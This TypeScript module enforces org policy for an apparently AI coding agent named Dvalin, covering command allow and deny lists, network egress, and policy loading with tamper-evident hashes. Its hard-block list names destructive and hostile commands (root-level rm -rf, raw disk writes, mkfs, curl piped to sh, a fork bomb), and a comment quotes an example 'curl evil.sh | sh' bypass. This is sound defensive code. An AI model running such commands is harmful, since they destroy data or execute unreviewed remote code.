import { readFileSync, existsSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { z } from 'zod';
import { sha256, canonicalJSON } from '../audit/hash.js';
import { EXIT } from './exitCodes.js';

/**
 * Org policy: what an organization, not the developer, lets Dvalin do.
 *
 * It bounds the commands Dvalin runs and whether they reach the network. Layers
 * are resolved by **narrowing (intersection)**: a repo-committed policy can only
 * make the machine-level one stricter, never wider.
 *
 * Dvalin runs on the developer's own machine, so policy is enforced by default
 * and tamper-*evident* (its hash is recorded in the audit log at run_start), not
 * tamper-*proof* against a hostile local admin.
 */

export const networkLevels = ['off', 'on'] as const;
export type NetworkLevel = (typeof networkLevels)[number];

/** Restrictiveness rank — lower is stricter. Used to pick the most restrictive level. */
const NETWORK_RANK: Record<NetworkLevel, number> = { off: 0, on: 1 };

/** The shape of a policy file as authored. Every field is optional; absent = unrestricted. */
export const orgPolicySchema = z
  .object({
    commands: z
      .object({
        allow: z.array(z.string()).optional(),
        deny: z.array(z.string()).optional(),
        defaultDeny: z.boolean().optional(),
      })
      .strict()
      .optional(),
    network: z.enum(networkLevels).optional(),
  })
  .strict();

export type OrgPolicyInput = z.infer<typeof orgPolicySchema>;

/** A fully-resolved policy: defaults applied, all sources narrowed together. */
export type ResolvedPolicy = {
  /** Shell command policy. `allow` (if set) is an allowlist; `deny` always blocks. */
  commands: { allow?: string[]; deny: string[]; defaultDeny: boolean };
  /** Outbound network posture for the processes Dvalin starts. */
  network: NetworkLevel;
};

/** The most permissive policy — equivalent to having no policy file at all. */
export function permissivePolicy(): ResolvedPolicy {
  return {
    commands: { deny: [], defaultDeny: false },
    network: 'on',
  };
}

/** A policy decision. When denied, `rule` names the constraint that blocked it. */
export type Decision = { allowed: true } | { allowed: false; rule: string };

/**
 * Thrown when the tool layer blocks a call by policy. Carries structured fields so a
 * frontend can render it as a native inline denial (e.g. `⛔ Blocked by policy: …`)
 * rather than a raw error, keeping the UX on par with mainstream coding agents.
 */
export class PolicyViolationError extends Error {
  readonly tool: string;
  readonly rule: string;
  readonly target: string;
  constructor(tool: string, rule: string, target: string) {
    super(`Blocked by policy: ${rule}`);
    this.name = 'PolicyViolationError';
    this.tool = tool;
    this.rule = rule;
    this.target = target;
  }
}

const ALLOW: Decision = { allowed: true };
const deny = (rule: string): Decision => ({ allowed: false, rule });

// ── Resolution (narrowing) ────────────────────────────────────────────────────
// Every combinator only ever *restricts*. Order of sources is therefore irrelevant
// to safety: a developer-supplied source can never widen an IT-supplied one.

// List-valued fields carry set semantics, so every combinator returns a sorted result.
// This makes the resolved policy canonical: its hash is independent of source order,
// which is exactly what a tamper-evidence hash needs.

function intersectList<T>(a: T[], b: T[]): T[] {
  const set = new Set(b);
  return a.filter(x => set.has(x)).sort();
}

/** Intersect two allowlists where "undefined" means "no restriction (all)". */
function intersectAllow(a: string[] | undefined, b: string[] | undefined): string[] | undefined {
  if (a === undefined) return b ? [...b].sort() : undefined;
  if (b === undefined) return [...a].sort();
  return intersectList(a, b);
}

function union(a: string[], b: string[] | undefined): string[] {
  return [...new Set([...a, ...(b ?? [])])].sort();
}

function moreRestrictiveNetwork(a: NetworkLevel, b: NetworkLevel): NetworkLevel {
  return NETWORK_RANK[a] <= NETWORK_RANK[b] ? a : b;
}

function minDefined(a: number | undefined, b: number | undefined): number | undefined {
  if (a === undefined) return b;
  if (b === undefined) return a;
  return Math.min(a, b);
}

/** Narrow a resolved policy by one authored source. Result is never wider than `base`. */
function narrow(base: ResolvedPolicy, next: OrgPolicyInput): ResolvedPolicy {
  return {
    commands: {
      allow: intersectAllow(base.commands.allow, next.commands?.allow),
      deny: union(base.commands.deny, next.commands?.deny),
      defaultDeny: base.commands.defaultDeny || (next.commands?.defaultDeny ?? false),
    },
    network: next.network ? moreRestrictiveNetwork(base.network, next.network) : base.network,
  };
}

/** Resolve a set of authored policies into one effective policy by narrowing. */
export function resolvePolicy(sources: OrgPolicyInput[]): ResolvedPolicy {
  return sources.reduce<ResolvedPolicy>(narrow, permissivePolicy());
}

// ── Decision functions (enforced by the tool layer in A2) ───────────────────────

/**
 * Is an outbound connection permitted for a process Dvalin starts?
 *
 * There is no model endpoint to make an exception for: no verdict consults a
 * model. So this is the whole of it — the posture either permits the process to
 * reach the network or it does not.
 */
export function checkEgress(p: ResolvedPolicy): Decision {
  return p.network === 'on' ? ALLOW : deny('network egress is disabled by policy (network: off)');
}

/**
 * Commands refused whatever the policy says. Unlike every other rule here these
 * are not authored, cannot be narrowed away, and have no allowlist escape: a
 * policy file is a blast-radius control, not a licence to wipe the disk.
 *
 * Each entry names a class of irreversible damage rather than a specific tool,
 * and is matched against every segment of a compound command as well as the
 * whole line — `ls && rm -rf ~` is `rm -rf ~`.
 */
const HARD_BLOCKED: { pattern: RegExp; what: string }[] = [
  // Recursive delete rooted at /, $HOME or a drive root. `rm -rf ./build` is
  // ordinary work and stays allowed; only the roots are unconditional.
  {
    pattern: /\brm\s+(?:-\w*\s+)*-\w*[rR]\w*\s+(?:-\w*\s+)*(?:\/|~|\$HOME|\$\{HOME\}|[A-Za-z]:[\\/])(?:\s|\*|$)/,
    what: 'a recursive delete of the filesystem root or home directory',
  },
  // Writing a raw device destroys partition tables and filesystems outright.
  { pattern: /\bdd\b[^|;]*\bof=\/dev\/(?!null\b|zero\b|random\b|urandom\b|tty\b|std)/, what: 'a raw write to a block device' },
  { pattern: /\bmkfs(\.\w+)?\b/, what: 'formatting a filesystem' },
  { pattern: />\s*\/dev\/(?:sd|nvme|hd|disk|rdisk)\w*/, what: 'a redirect onto a block device' },
  // Piping a downloaded script straight into a shell executes code nobody read.
  {
    pattern: /\b(?:curl|wget|iwr|Invoke-WebRequest)\b[^|]*\|\s*(?:sudo\s+)?(?:ba|z|k|da|fi)?sh\b/,
    what: 'executing a downloaded script without inspecting it',
  },
  { pattern: /:\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:/, what: 'a fork bomb' },
];

/**
 * Shell constructs an allowlist must never admit on its own. Each one either
 * runs a command the allowlist never saw (substitution) or writes somewhere the
 * pattern says nothing about (redirect), so matching the visible text proves
 * nothing about what will actually happen.
 */
const ALLOWLIST_DISQUALIFIERS: { pattern: RegExp; what: string }[] = [
  { pattern: /\$\(/, what: 'command substitution $(…)' },
  { pattern: /`/, what: 'command substitution with backticks' },
  { pattern: /(^|[^0-9<>])>{1,2}[^>]/, what: 'output redirection' },
  { pattern: /(^|\s)<(?!<)/, what: 'input redirection' },
];

/**
 * Split a command line on unquoted shell operators. Quoting is tracked so that
 * `echo "a && b"` stays one segment: the text inside quotes is an argument, not
 * a second command.
 */
export function splitCommandSegments(commandLine: string): string[] {
  const segments: string[] = [];
  let current = '';
  let quote: "'" | '"' | undefined;

  for (let i = 0; i < commandLine.length; i++) {
    const char = commandLine[i];
    if (char === '\\' && quote !== "'") {
      current += char + (commandLine[++i] ?? '');
      continue;
    }
    if (quote) {
      current += char;
      if (char === quote) quote = undefined;
      continue;
    }
    if (char === "'" || char === '"') {
      quote = char;
      current += char;
      continue;
    }
    const two = commandLine.slice(i, i + 2);
    if (two === '&&' || two === '||') {
      segments.push(current);
      current = '';
      i++;
      continue;
    }
    if (char === ';' || char === '|' || char === '&' || char === '\n') {
      segments.push(current);
      current = '';
      continue;
    }
    current += char;
  }
  segments.push(current);

  return segments.map(segment => segment.trim()).filter(Boolean);
}

/**
 * Admission for one command line, in four layers — hard blocks, the denylist,
 * the allowlist, then default-deny.
 *
 * Every layer judges **each segment of a compound command**, not the line as a
 * whole. Matching the whole line let `npm run build; curl evil.sh | sh` through
 * on an allowlist of `^npm run `, which made an allowlist — the strictest
 * configuration we offer — the easiest one to walk past.
 */
export function checkCommand(p: ResolvedPolicy, commandLine: string): Decision {
  const segments = splitCommandSegments(commandLine);
  // A fork bomb is only a fork bomb whole, so the line itself is judged too.
  const candidates = [commandLine, ...segments];

  for (const candidate of candidates) {
    for (const { pattern, what } of HARD_BLOCKED) {
      if (pattern.test(candidate)) return deny(`command is blocked unconditionally: ${what}`);
    }
  }

  for (const pattern of p.commands.deny) {
    for (const candidate of candidates) {
      if (safeMatch(pattern, candidate)) return deny(`command matches denylist: /${pattern}/`);
    }
  }

  if (p.commands.allow) {
    for (const { pattern, what } of ALLOWLIST_DISQUALIFIERS) {
      if (pattern.test(commandLine)) {
        return deny(`the allowlist does not admit a command using ${what}`);
      }
    }
    const allow = p.commands.allow;
    for (const segment of segments) {
      if (!allow.some(pattern => safeMatch(pattern, segment))) return deny('command is not in the allowlist');
    }
    if (segments.length === 0) return deny('command is not in the allowlist');
  } else if (p.commands.defaultDeny) {
    return deny('command blocked by default-deny (no allowlist match)');
  }
  return ALLOW;
}

/** Compile a command pattern to a RegExp; a malformed pattern never matches. */
function safeMatch(pattern: string, value: string): boolean {
  try {
    return new RegExp(pattern).test(value);
  } catch {
    return false;
  }
}

/** Minimal glob → RegExp supporting `**`, `*`, and `?`. Anchored full-string match. */
function globToRegExp(glob: string): RegExp {
  let re = '';
  for (let i = 0; i < glob.length; i++) {
    const c = glob[i];
    if (c === '*') {
      if (glob[i + 1] === '*') {
        re += '.*';
        i++;
      } else {
        re += '[^/]*';
      }
    } else if (c === '?') {
      re += '[^/]';
    } else {
      re += c.replace(/[.+^${}()|[\]\\]/g, '\\$&');
    }
  }
  return new RegExp(`^${re}$`);
}

// ── Loading from disk ───────────────────────────────────────────────────────────

/** A policy source on disk, with its integrity hash for tamper-evidence. */
export type PolicySource = {
  /** Layer: machine, repository, or an optional per-run narrowing overlay. */
  layer: 'machine' | 'repo' | 'runtime';
  path: string;
  present: boolean;
  /** SHA-256 of the raw file content; null when absent. */
  hash: string | null;
  /** Parse/validation error, if the file existed but could not be applied. */
  error?: string;
};

/** Resolved policy plus provenance: which files contributed and their hashes. */
export type LoadedPolicy = {
  policy: ResolvedPolicy;
  sources: PolicySource[];
  /** What the repo layer's file says; `{}` when there is none. */
  repo: OrgPolicyInput;
  /** SHA-256 of the canonicalized resolved policy — recorded at run_start. */
  hash: string;
};

/** Machine-level policy path (IT-pushed). Overridable for tests. */
export function machinePolicyPath(): string {
  return process.env.DVALINCODE_POLICY_FILE ?? path.join(os.homedir(), '.dvalincode', 'policy.json');
}

/** Repo-level policy path (team-committed, narrowing only). */
export function repoPolicyPath(cwd: string): string {
  return path.join(cwd, 'dvalin.policy.json');
}

/** Optional per-run narrowing policy, used by governed evaluation harnesses. */
export function runtimePolicyPath(): string | undefined {
  return process.env.DVALINCODE_RUNTIME_POLICY_FILE || undefined;
}

/** Hash of a resolved policy, for the audit run_start record and `trust`. */
export function policyHash(policy: ResolvedPolicy): string {
  return sha256(canonicalJSON(policy));
}

function readSource(layer: PolicySource['layer'], file: string): { source: PolicySource; parsed?: OrgPolicyInput } {
  let raw: string;
  try {
    raw = readFileSync(file, 'utf8');
  } catch (err) {
    if ((err as NodeJS.ErrnoException).code === 'ENOENT') {
      return { source: { layer, path: file, present: false, hash: null } };
    }
    return { source: { layer, path: file, present: true, hash: null, error: errMsg(err) } };
  }
  const hash = sha256(raw);
  try {
    const parsed = orgPolicySchema.parse(JSON.parse(raw));
    return { source: { layer, path: file, present: true, hash }, parsed };
  } catch (err) {
    // Returned rather than thrown so `loadPolicy` can name every bad layer at once.
    return { source: { layer, path: file, present: true, hash, error: errMsg(err) } };
  }
}

/** Keys an older schema accepted. Nothing enforced them, so they were removed; see docs/POLICY-REFERENCE.md. */
const REMOVED_POLICY_KEYS = new Set([
  'modes', 'providers', 'models', 'paths', 'tools', 'mcp',
  'maxToolCalls', 'maxTokens', 'maxCostUsd', 'unattended',
]);

/**
 * A policy file exists and cannot be applied, so nothing may run under it.
 *
 * Falling back to the other layers would lift every limit the file sets, valid
 * ones included, and only its author would know. The run is refused instead.
 */
export class PolicyLoadError extends Error {
  readonly exitCode = EXIT.policyViolation;
  readonly sources: PolicySource[];
  constructor(sources: PolicySource[]) {
    super([
      'Refusing to run: an org policy file cannot be applied.',
      ...sources.map(source => `  ${source.layer} policy ${source.path}\n    ${source.error}`),
      'Fix or remove the file, then run again. See docs/POLICY-REFERENCE.md.',
    ].join('\n'));
    this.name = 'PolicyLoadError';
    this.sources = sources;
  }
}

/**
 * Discover and resolve the effective policy for a workspace.
 * Reads the machine layer then the repo layer; narrows them together.
 *
 * An absent file sets no limits. A file that exists and cannot be read, parsed
 * or validated throws `PolicyLoadError`: this is the one place every scan and
 * check gets its policy from, so no caller has to remember to look.
 */
export function loadPolicy(cwd: string = process.cwd()): LoadedPolicy {
  const results = [
    readSource('machine', machinePolicyPath()),
    readSource('repo', repoPolicyPath(cwd)),
  ];
  const runtime = runtimePolicyPath();
  if (runtime) results.push(readSource('runtime', runtime));
  const unusable = results.map(r => r.source).filter(source => source.error !== undefined);
  if (unusable.length) throw new PolicyLoadError(unusable);
  const inputs = results.flatMap(r => (r.parsed ? [r.parsed] : []));
  const policy = resolvePolicy(inputs);
  return {
    policy,
    sources: results.map(r => r.source),
    repo: results.find(r => r.source.layer === 'repo')?.parsed ?? {},
    hash: policyHash(policy),
  };
}

/** One Zod issue per line — used by `dvalincode policy check` for readable authoring feedback. */
export function formatZodIssues(err: z.ZodError): string[] {
  return err.issues.map(i => {
    const field = i.path.length ? i.path.join('.') : '(root)';
    const hint = policyIssueHint(i);
    return `${field}: ${i.message}${hint ? ` — ${hint}` : ''}`;
  });
}

export type PolicyValidationFailure = {
  ok: false;
  kind: 'missing' | 'read' | 'json' | 'schema';
  path: string;
  errors: string[];
};

export type PolicyValidationSuccess = {
  ok: true;
  path: string;
  fileHash: string;
  parsed: OrgPolicyInput;
};

/** Validate a policy file against `orgPolicySchema` without loading other layers. */
export function validatePolicyFile(file: string): PolicyValidationSuccess | PolicyValidationFailure {
  const resolved = path.resolve(file);
  if (!existsSync(resolved)) {
    return { ok: false, kind: 'missing', path: resolved, errors: ['file does not exist'] };
  }
  let raw: string;
  try {
    raw = readFileSync(resolved, 'utf8');
  } catch (err) {
    return { ok: false, kind: 'read', path: resolved, errors: [errMsg(err)] };
  }
  let json: unknown;
  try {
    json = JSON.parse(raw);
  } catch (err) {
    return {
      ok: false,
      kind: 'json',
      path: resolved,
      errors: [err instanceof Error ? err.message : String(err)],
    };
  }
  const parsed = orgPolicySchema.safeParse(json);
  if (!parsed.success) {
    return { ok: false, kind: 'schema', path: resolved, errors: formatZodIssues(parsed.error) };
  }
  return { ok: true, path: resolved, fileHash: sha256(raw), parsed: parsed.data };
}

export type PolicyCheckSuccess = {
  ok: true;
  path: string;
  policy: ResolvedPolicy;
  hash: string;
  sources: PolicySource[];
  /** Set when the machine layer exists but could not be applied. A run would refuse it. */
  machineWarning?: string;
};

export type PolicyCheckFailure = PolicyValidationFailure;

/**
 * Validate `file` and resolve the effective policy after narrowing with the machine layer.
 * The checked file must be valid; a malformed machine policy is skipped with `machineWarning`.
 */
export function resolveCheckedPolicy(
  file: string,
  cwd: string = process.cwd(),
): PolicyCheckSuccess | PolicyCheckFailure {
  const resolved = path.resolve(cwd, file);
  const validation = validatePolicyFile(resolved);
  if (!validation.ok) return validation;

  const machinePath = path.resolve(machinePolicyPath());
  const machine = readSource('machine', machinePath);
  const inputs: OrgPolicyInput[] = [];
  if (machine.parsed && resolved !== machinePath) inputs.push(machine.parsed);
  inputs.push(validation.parsed);
  const policy = resolvePolicy(inputs);

  const sources: PolicySource[] = [];
  if (resolved !== machinePath) sources.push(machine.source);
  sources.push({
    layer: resolved === machinePath ? 'machine' : 'repo',
    path: resolved,
    present: true,
    hash: validation.fileHash,
  });

  return {
    ok: true,
    path: resolved,
    policy,
    hash: policyHash(policy),
    sources,
    machineWarning: machine.source.error,
  };
}

/** What to do about a key or value that an older version accepted. */
function policyIssueHint(issue: z.core.$ZodIssue): string | undefined {
  if (issue.code === 'unrecognized_keys' && issue.path.length === 0) {
    const removed = issue.keys.filter(key => REMOVED_POLICY_KEYS.has(key));
    if (removed.length) return `no longer supported, because nothing enforced it; delete ${removed.join(', ')}`;
  }
  if (issue.path.join('.') === 'network') return 'if this was `endpoint-only`, use "off": for the processes Dvalin starts they were the same';
  return undefined;
}

function errMsg(err: unknown): string {
  if (err instanceof z.ZodError) return formatZodIssues(err).join('; ');
  return err instanceof Error ? err.message : String(err);
}
